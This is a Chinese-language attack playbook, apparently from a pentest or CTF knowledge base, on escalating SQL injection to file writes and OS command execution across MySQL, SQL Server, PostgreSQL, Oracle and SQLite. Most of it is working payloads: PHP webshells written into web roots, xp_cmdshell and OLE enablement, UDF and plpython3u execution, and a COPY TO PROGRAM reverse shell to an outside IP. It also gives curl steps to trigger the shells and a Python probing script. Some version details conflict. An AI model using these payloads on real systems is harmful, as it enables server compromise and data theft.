---
title: SQL 注入到系统权限：MySQL/MSSQL/PostgreSQL/Oracle/SQLite 写文件与命令执行
categories: ["web"]
topics: ["INTO OUTFILE 与 secure_file_priv", "general_log 与 UDF", "xp_cmdshell 与 sp_OACreate", "COPY TO PROGRAM 与 lo_export", "DBMS_SCHEDULER 执行", "SQLite ATTACH/load_extension"]
signals: ["secure_file_priv 非空或为空串", "Msg 15281 xp_cmdshell 被禁用", "xp_cmdshell 需 sysadmin", "COPY TO PROGRAM superuser only", "ORA-27486 insufficient privileges", "load_extension 默认关闭"]
load_when: 注入已能读数据，需要进一步写 webshell、落地文件或执行系统命令，必须先判断 FILE/sysadmin/superuser/EXECUTE 等权限前置是否满足时加载。
---

# 从 SQL 注入到系统权限

> **适用版本**：MySQL 5.7/8.x、SQL Server 2012–2022、PostgreSQL 9.6–17、Oracle 11g–23ai、SQLite 3.8+
> **最后更新**：2026-12-06
> **覆盖**：五库「写文件/执行命令」的权限前置、确认语句、payload 与失败分支；`secure_file_priv`、`xp_cmdshell` 两段开启、`COPY TO PROGRAM`、`DBMS_SCHEDULER`、`load_extension`
> **参考**：见文末「参考来源」

## 识别与 Triage

先回答三个问题，再动手：**①账号有写盘权限吗 ②路径受白名单限制吗 ③能有命令执行权限吗**。三者有一个否，这条链就死，别浪费时间写 payload。

```sql
-- MySQL
SELECT current_user(), @@secure_file_priv, @@plugin_dir, @@datadir;
SELECT * FROM information_schema.user_privileges WHERE privilege_type IN ('FILE','SUPER');
-- SQL Server
SELECT SUSER_SNAME(), IS_SRVROLEMEMBER('sysadmin');
SELECT name,value_in_use FROM sys.configurations WHERE name IN ('xp_cmdshell','Ole Automation Procedures','show advanced options');
-- PostgreSQL
SELECT current_user, usesuper FROM pg_user WHERE usename=current_user;
SELECT rolname FROM pg_roles WHERE pg_has_role(current_user, oid, 'member');
-- Oracle
SELECT * FROM session_privs;          -- 找 CREATE JOB / CREATE EXTERNAL JOB
```

| 现象 | 含义 | 结论 |
| --- | --- | --- |
| `@@secure_file_priv` 为路径 | `INTO OUTFILE` 只能落该目录 | 看 web 根是否在白名单内 |
| `@@secure_file_priv` 为 `NULL` | 不限路径（部分老包/Docker） | 直接写站点目录 |
| `@@secure_file_priv` 为 `''` | 文件导入导出**禁用** | 转 `general_log`/UDF |
| `Msg 15281` | `xp_cmdshell` 或 Ole Automation 被禁用 | 有 sysadmin 才能开 |
| `IS_SRVROLEMEMBER('sysadmin')=0` | 非 sysadmin | 转换思路（`xp_dirtree` 出网等） |
| `COPY TO PROGRAM` 报 must be superuser | 无 `pg_execute_server_program` | 转 `lo_export` |
| `ORA-27486` | 缺 `CREATE EXTERNAL JOB` | 放弃 OS 链 |
| `load_extension` 报 not authorized | SQLite 扩展默认关闭 | 转 `ATTACH` 写文件 |

## 核心知识点

### 1. 权限前置总表

| 库 | 目标 | 需要的权限 | 确认方式 | 典型失败报错 |
| --- | --- | --- | --- | --- |
| MySQL | `INTO OUTFILE/DUMPFILE` | `FILE` + `secure_file_priv` 允许 + 目录可写 | `SELECT @@secure_file_priv` | `ERROR 1290`、`Can't create/write`（1）、`File exists`（1086） |
| MySQL | `general_log` 写文件 | `SUPER`（8.0 `SYSTEM_VARIABLES_ADMIN`） | `SHOW GRANTS` / `session_privs` | `ERROR 1227 need SUPER` |
| MySQL | UDF 命令执行 | `FILE` + 写 `plugin_dir` + `INSERT on mysql` | `SELECT @@plugin_dir` | `Can't open shared library`、`Access denied` |
| MSSQL | `xp_cmdshell` | `sysadmin`（或 `CONTROL SERVER`） | `IS_SRVROLEMEMBER('sysadmin')` | `Msg 15281`（禁用）、`Msg 229`（无权限） |
| MSSQL | `sp_OACreate` | `sysadmin` + Ole Automation 开启 | `sys.configurations` | `Msg 15281` |
| MSSQL | `xp_dirtree` UNC | 通常 `PUBLIC` 即可 | 直接发 | `Msg 1326`（凭据失败）|
| PostgreSQL | `COPY ... TO PROGRAM` | 9.x 超管；11+ `pg_execute_server_program` | `pg_roles` 成员关系 | `must be superuser` |
| PostgreSQL | `lo_export` | 超管；11+ `pg_write_server_files` | 同上 | `permission denied for function lo_export` |
| Oracle | `DBMS_SCHEDULER` 命令 | `CREATE JOB` + `CREATE EXTERNAL JOB` | `session_privs` | `ORA-27486` |
| SQLite | 写文件 | `ATTACH` 语句可用 + 目录可写 | 直接发 | `unable to open database` |

### 2. MySQL：三个写文件通道

```sql
-- ① 直接写 shell（目标文件必须不存在）
SELECT '<?php system($_GET[0]);?>' INTO OUTFILE '/var/www/html/a.php';
SELECT 0x3c3f7068702073797374656d28245f4745545b305d293b3f3e INTO DUMPFILE '/var/www/html/b.php';
-- ② 过滤 <? 时改用短标签或无标签
SELECT '<?=`$_GET[0]`;?>' INTO DUMPFILE '/var/www/html/c.php';
-- ③ 日志落盘（OUTFILE 被 secure_file_priv 挡住时）
SET GLOBAL log_output='FILE';
SET GLOBAL general_log_file='/var/www/html/d.php';
SET GLOBAL general_log=1;
SELECT '<?php system($_GET[0]);?>';
SET GLOBAL general_log=0;
-- ④ UDF
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so';
SELECT sys_eval('id');
```

要点：`OUTFILE` 会在每行末尾加 `\n` 并转义特殊字符，二进制一律用 `DUMPFILE`（不转义、不加换行）；写不了多行 PHP 时用单行短标签；`0x` 十六进制整体写可绕过引号/`<?` 过滤。`general_log` 的内容会包含整条 SQL 与时间戳，仍需保证写入内容不被 logger 截断（`SELECT` 里有换行会被拆行）。

### 3. SQL Server：xp_cmdshell 与 OLE

```sql
-- 两段开启：先 show advanced options，再改 xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
-- 写文件也可以直接借 shell
EXEC xp_cmdshell 'echo ^<?php system($_GET[0]);?^> > C:\inetpub\wwwroot\a.php';
-- OLE Automation：无 xp_cmdshell 时的替代（同样需 sysadmin + 开关）
EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;
DECLARE @shell INT;
EXEC sp_OACreate 'WScript.Shell', @shell OUTPUT;
EXEC sp_OAMethod @shell, 'Run', NULL, 'cmd /c whoami > C:\inetpub\wwwroot\o.txt';
```

判读：`Msg 15281 ... because it is turned off` = 功能被禁用（不是权限）；开启需要 `sysadmin`，普通 `db_owner` 会在 `sp_configure` 上拿到 `Msg 229`。`sp_OACreate` 被禁时报同样的 15281，但配置项是 `Ole Automation Procedures`。UNC 出网（`xp_dirtree '\\attacker\x'`）不需要写权限，细节见 `web-sqli-oob-exfil.md`；`OPENROWSET(BULK)` 读文件见 `web-mssql-injection.md`。

### 4. PostgreSQL：COPY TO PROGRAM 与 lo_export

```sql
-- 9.3+：命令执行（10+ 用 pg_execute_server_program 角色）
COPY (SELECT '') TO PROGRAM 'id > /tmp/o';
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/10.10.14.7/9001 0>&1"';
-- 写文件：COPY TO 只能写 server 端路径，且路径受角色限制
COPY (SELECT '<?php system($_GET[0]);?>') TO '/var/www/html/a.php';
-- 大对象导出（超管 / pg_write_server_files）
SELECT lo_from_bytea(0, '<?php system($_GET[0]);?>'::bytea);
SELECT lo_export(lo_creat(-1), '/var/www/html/b.php');
-- 读文件（超管 / pg_read_server_files）
SELECT pg_read_file('/etc/passwd', 0, 1000);
```

**重要纠偏**：PostgreSQL **没有** `pg_write_file()`。`src/backend/utils/adt/genfile.c` 只导出 `pg_read_file`/`pg_read_binary_file`/`pg_stat_file`/`pg_ls_dir`（及 log/tmp 变体）。写文件只能用 `COPY ... TO`、`lo_export`，或 `COPY TO PROGRAM` 借 shell 写。

版本差异：9.x 全部要求超级用户；11 起引入 `pg_read_server_files`/`pg_write_server_files`/`pg_execute_server_program` 三个预定义角色，可以只授其一。非 `pg_read_server_files` 成员时，绝对路径只允许落在 DataDir 或 `Log_directory` 下，否则报 `absolute path not allowed` / `path must be in or below the data directory`。

### 5. PostgreSQL 扩展：plpython3u / plperlu

```sql
CREATE EXTENSION plpython3u;
CREATE FUNCTION f() RETURNS text AS $$
  import subprocess
  return subprocess.check_output(['id']).decode()
$$ LANGUAGE plpython3u;
SELECT f();
```

前置：`plpython3u` 是 **untrusted** 语言，`CREATE EXTENSION`/`CREATE FUNCTION ... LANGUAGE plpython3u` 都需要超级用户；`plperl` 是 trusted（普通用户可建，但运行在受限环境、无 `system()`），`plperlu` 才是不受限的。服务器需装 `postgresql-plpython3-*` 包，缺了报 `could not access file "$libdir/plpython3"`。

### 6. Oracle：DBMS_SCHEDULER 与 Java

```sql
BEGIN
  DBMS_SCHEDULER.CREATE_JOB('j1', 'EXECUTABLE', NULL, NULL, NULL,
    NULL, FALSE, NULL, NULL, NULL, NULL, NULL, NULL);
END;
```

实际要传 `job_type=>'EXECUTABLE'`、`job_action=>'/bin/sh'`、`number_of_arguments=>2`，再用 `SET_JOB_ARGUMENT_VALUE` 填 `-c` 与命令，最后 `ENABLE`。前置是 `CREATE JOB` **加** `CREATE EXTERNAL JOB`（后者才允许跑外部可执行文件），缺后者报 `ORA-27486: insufficient privileges`。Java 存储过程需要 `CREATE PROCEDURE` + `DBMS_JAVA` 的 `JAVA_ADMIN` 授权，链路更长、命中率更低。

### 7. SQLite：ATTACH 与 load_extension

```sql
ATTACH DATABASE '/var/www/html/a.php' AS x;                 -- 建文件（内容需再建表写入）
CREATE TABLE x.t (c TEXT);
INSERT INTO x.t VALUES ('<?php system($_GET[0]);?>');
SELECT load_extension('/tmp/evil.so');                      -- 默认关闭
```

`load_extension` 从 3.8.7 起**默认禁用**，需 `sqlite3_enable_load_extension()` 或 PHP/PDO 显式打开（多数框架不开）；`ATTACH` 反而常可用，配合 `CREATE TABLE`/`INSERT` 能写出任意内容（SQLite 文件头会污染，纯文本 shell 需靠 `.htaccess`/解析技巧绕）。细节见 `web-sqlite-injection.md`。

### 8. 落地顺序与反例

优先级：**能写站内目录 → 直接写 shell；只能写白名单目录 → 写日志/UDF 或借应用功能读回；只能命令执行 → 反弹 shell 或写文件再访问**。反例：`INTO OUTFILE` 成功但 404，通常是写到了 `@@datadir` 而非站点根；`xp_cmdshell` 可用但 `whoami` 是 `nt service\mssqlserver`，说明是低权服务账号，需再看 `icacls`/`whoami /priv`。

## 攻击链与解题流程

### Step 1 确认回显与账号权限

**目的**：拿到 `current_user` 与关键权限位，决定后面所有分支。
**命令**
```bash
curl -s -G --data-urlencode "id=1 UNION SELECT current_user(),@@secure_file_priv,@@plugin_dir,@@datadir-- -" "http://T/p"
curl -s -G --data-urlencode "id=1;SELECT SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin')-- -" "http://T/p"
```
**失败分支**
- 无 UNION：用报错回显或时间盲注取同名字段（见 `web-sqli.md`）。
- 堆叠被禁：`IS_SRVROLEMEMBER` 可放进 `AND 1=(...)` 谓词，不需要堆叠。
- 变量不可读：`@@secure_file_priv` 报未知变量说明不是 MySQL，回到方言识别。

### Step 2 选通道并验证「可写」

**目的**：用最小代价确认写盘能力，而不是直接写 shell。
**命令**
```sql
SELECT 'x' INTO OUTFILE '/tmp/t.txt';                       -- MySQL：能写即成功
COPY (SELECT 'x') TO '/tmp/t.txt';                          -- PostgreSQL
EXEC xp_cmdshell 'echo x > C:\Windows\Temp\t.txt';          -- MSSQL（需已开启）
```
**失败分支**
- `ERROR 1290`：`secure_file_priv` 限制 → 换白名单目录或转日志。
- `ERROR 13 Can't create/write`：权限/AppArmor → 换目录（`/tmp`、`@@datadir`）。
- `Msg 15281`：功能关闭 → 先两段开启；无 sysadmin 就放弃。

### Step 3 写 shell 或落 payload

**目的**：把可执行内容落到 web 可达路径。
**命令**
```sql
SELECT 0x3c3f7068702073797374656d28245f4745545b305d293b3f3e INTO DUMPFILE '/var/www/html/a.php';
COPY (SELECT '<?php system($_GET[0]);?>') TO '/var/www/html/a.php';
EXEC xp_cmdshell 'certutil -decode C:\Windows\Temp\a.b64 C:\inetpub\wwwroot\a.aspx';
```
**失败分支**
- 写入被 `<?` 过滤：用 `0x` 十六进制或短标签；MSSQL 用 `certutil`/`bitsadmin` 下载后解码。
- 文件被追加换行破坏：MySQL 用 `DUMPFILE`；PG 的 `COPY TO` 一定会带行尾，PHP 需容忍尾部空行。
- 目录不可写但可读：转「写日志 + LFI 包含」。

### Step 4 命令执行与提权

**目的**：从文件落地升级为直接命令，或借命令写更稳的马。
**命令**
```sql
SELECT sys_eval('id');                                        -- MySQL UDF
EXEC xp_cmdshell 'whoami /priv';                              -- MSSQL
COPY (SELECT '') TO PROGRAM 'id > /tmp/o';                    -- PostgreSQL
```
**失败分支**
- `sys_eval` 不存在：UDF 未装成功（`plugin_dir` 不可写/架构不符），回 Step 3。
- `xp_cmdshell` 返回 NULL 且有错误：看 `Msg` 编号，229=权限、15281=禁用。
- `COPY TO PROGRAM` 报 superuser：确认 `pg_has_role` 成员关系，或改用 `lo_export` 写文件。

### Step 5 校验与清理

**目的**：确认 shell 可用、路径正确，避免「写成功但访问不到」。
**命令**
```bash
curl -s "http://T/a.php?0=id"
curl -s -o /dev/null -w '%{http_code}\n' "http://T/b.php"
```
**失败分支**
- 404：路径不在站点根（对照 `@@datadir`/`@@basedir`/IIS 物理路径）。
- 500：内容被截断或解析失败（PHP 标签不完整）——改短标签或完整 `<?php`。
- 403：写了 `.php` 但目录禁执行，尝试改扩展名或写 `.htaccess`。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `secure_file_priv` 非空 | `ERROR 1290` | 写白名单目录 + LFI 包含；或转 `general_log` |
| `<?` 被过滤 | 应用层过滤关键字 | `0x` 十六进制整写、短标签 `<?=`、`<script language=php>` |
| 目标文件已存在 | `File ... already exists`（1086） | 换文件名/子目录；或先 `LOAD_FILE` 确认内容 |
| 目录不可写 | `Can't create/write` | 换 `/tmp`、`@@datadir`、上传目录 |
| 无 `FILE` 权限 | `LOAD_FILE` 恒 NULL | 转日志（需 SUPER）或 UDF（需 INSERT on mysql） |
| `xp_cmdshell` 被禁 | `Msg 15281` | 两段开启；或 `sp_OACreate`（同样需 sysadmin） |
| 非 sysadmin | `Msg 229` | 转 `xp_dirtree` UNC 出网、`OPENROWSET` 读文件 |
| PG 非超管 | `must be superuser` | 找 `pg_execute_server_program` 成员；否则放弃命令链 |
| Oracle 缺 EXTERNAL JOB | `ORA-27486` | 转 `UTL_FILE` + 目录对象写文件 |
| SQLite 扩展关闭 | `not authorized` | 用 `ATTACH` + `CREATE TABLE`/`INSERT` 写文件 |

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| python | 3.11+ | 权限探测脚本 | 标准库 + requests |
| curl | 8.x | 手工验证 | 写文件后必用 `curl` 回读 |
| sqlmap | 1.8+ | `--os-shell`/`--file-write` | 依赖同样的权限前置 |

### 模板：跨库「写盘能力」一次性探测（python）

```python
import sys, requests

BASE, PARAM = "http://T/p", "id"
S = requests.Session()
HIT = ("root:", "uid=", "www-data", "success")      # 按目标调整判据

def send(expr):
    r = S.get(BASE, params={PARAM: f"1 UNION SELECT {expr}-- -"}, timeout=10)
    return r.status_code, r.text

CHECKS = [
    ("mysql-var", "@@version,@@secure_file_priv,@@plugin_dir"),
    ("mssql-var", "@@version,(SELECT IS_SRVROLEMEMBER('sysadmin')),(SELECT SUSER_SNAME())"),
    ("pg-var", "version(),(SELECT current_user),''"),
]

if __name__ == "__main__":
    for name, expr in CHECKS:
        code, body = send(expr)
        print(f"== {name} [{code}] " + body[:160].replace("\n", " "))
    # 写盘探测（三种语法各试一次，谁不报 1290/15281 谁可用）
    for label, expr in [
        ("outfile", "'x' INTO OUTFILE '/tmp/wt.txt'"),
        ("dumptable", "1"),
    ]:
        code, body = send(expr)
        bad = any(k in body for k in ("1290", "Syntax error", "15281", "must be superuser"))
        print(f"== {label}: {'blocked' if bad else 'maybe ok'}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把「功能禁用」当「权限不足」 | 一直重试同一 payload | 区分 `Msg 15281`（禁用）与 `Msg 229`（无权） |
| 以为 `INTO OUTFILE` 会覆盖 | `File ... already exists` | 每次换名；或先删（通常做不到） |
| 用 OUTFILE 写二进制 | shell 被 `\n`/转义破坏 | 二进制一律 `INTO DUMPFILE` |
| 认为 PG 有 `pg_write_file` | 函数不存在 | 写文件只能用 `COPY TO`/`lo_export`/`TO PROGRAM` |
| 忘了 11+ 的角色差异 | 报 must be superuser 就放弃 | 查 `pg_has_role` 的 `pg_*_server_*` 成员 |
| `general_log` 已指表 | 改 `general_log_file` 无效 | 先 `SET GLOBAL log_output='FILE'` |
| UDF 只确认 `FILE` | `Access denied` on mysql | 还需 `INSERT on mysql`，且 `plugin_dir` 可写 |
| `ATTACH` 写出 SQLite 头 | 文件不是合法 PHP | 用 `.htaccess`/二次解析，或改扩展名 |
| 写完不验证 | 404/500 才发现路径错 | 每写必 `curl` 回读一次 |

## 进阶方向

- 五库的「写盘 → 执行」桥接矩阵可以做成交互脚本：输入 `current_user` 与权限位，输出可行链与所需 payload，接在 `web-sqli-waf-bypass.md` 的传输层绕过之后。
- MySQL 8 的 `/*+ SET_VAR(...) */` 与 `general_log` 组合（免堆叠改会话变量）值得实测，能砍掉「堆叠被禁」这一大类失败。
- MSSQL 的 `sp_OACreate`+`ADODB.Stream` 可写二进制文件，比 `certutil` 下载链更隐蔽，但同样要 sysadmin——`web-mssql-injection.md` 已有语法，本文只保留权限判定。
- 写文件之外的出网通道（MySQL UNC、MSSQL `xp_dirtree`、PG `COPY TO PROGRAM`、Oracle `UTL_HTTP`）见 `web-sqli-oob-exfil.md`；`COPY TO PROGRAM`/`lo_export` 的版本差异见 `web-postgres-injection.md`；通用流程见 `web-sqli.md`。

## 参考来源

1. MySQL 8.0 Reference Manual — `SELECT ... INTO` 与 `secure_file_priv` — https://dev.mysql.com/doc/refman/8.0/en/select-into.html （访问于 2026-12-06）
2. MySQL 8.0 Reference Manual — The General Query Log（`log_output`/`general_log_file`）— https://dev.mysql.com/doc/refman/8.0/en/query-log.html （访问于 2026-12-06）
3. Microsoft Learn — xp_cmdshell (Transact-SQL) — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql （访问于 2026-12-06）
4. Microsoft Learn — Ole Automation Procedures 服务器配置选项 — https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/ole-automation-procedures-server-configuration-option （访问于 2026-12-06）
5. PostgreSQL Documentation — COPY（`TO PROGRAM` 需超级用户或 `pg_execute_server_program`）— https://www.postgresql.org/docs/current/sql-copy.html （访问于 2026-12-06）
6. PostgreSQL Documentation — Large Objects（`lo_export`/`lo_import` 权限）— https://www.postgresql.org/docs/current/lo-funcs.html （访问于 2026-12-06）
7. Oracle Database PL/SQL Packages — `DBMS_SCHEDULER`（`CREATE_JOB`/`CREATE_EXTERNAL_JOB`）— https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/DBMS_SCHEDULER.html （访问于 2026-12-06）
8. SQLite — Run-Time Loadable Extensions（`load_extension` 默认关闭）— https://sqlite.org/loadext.html （访问于 2026-12-06）
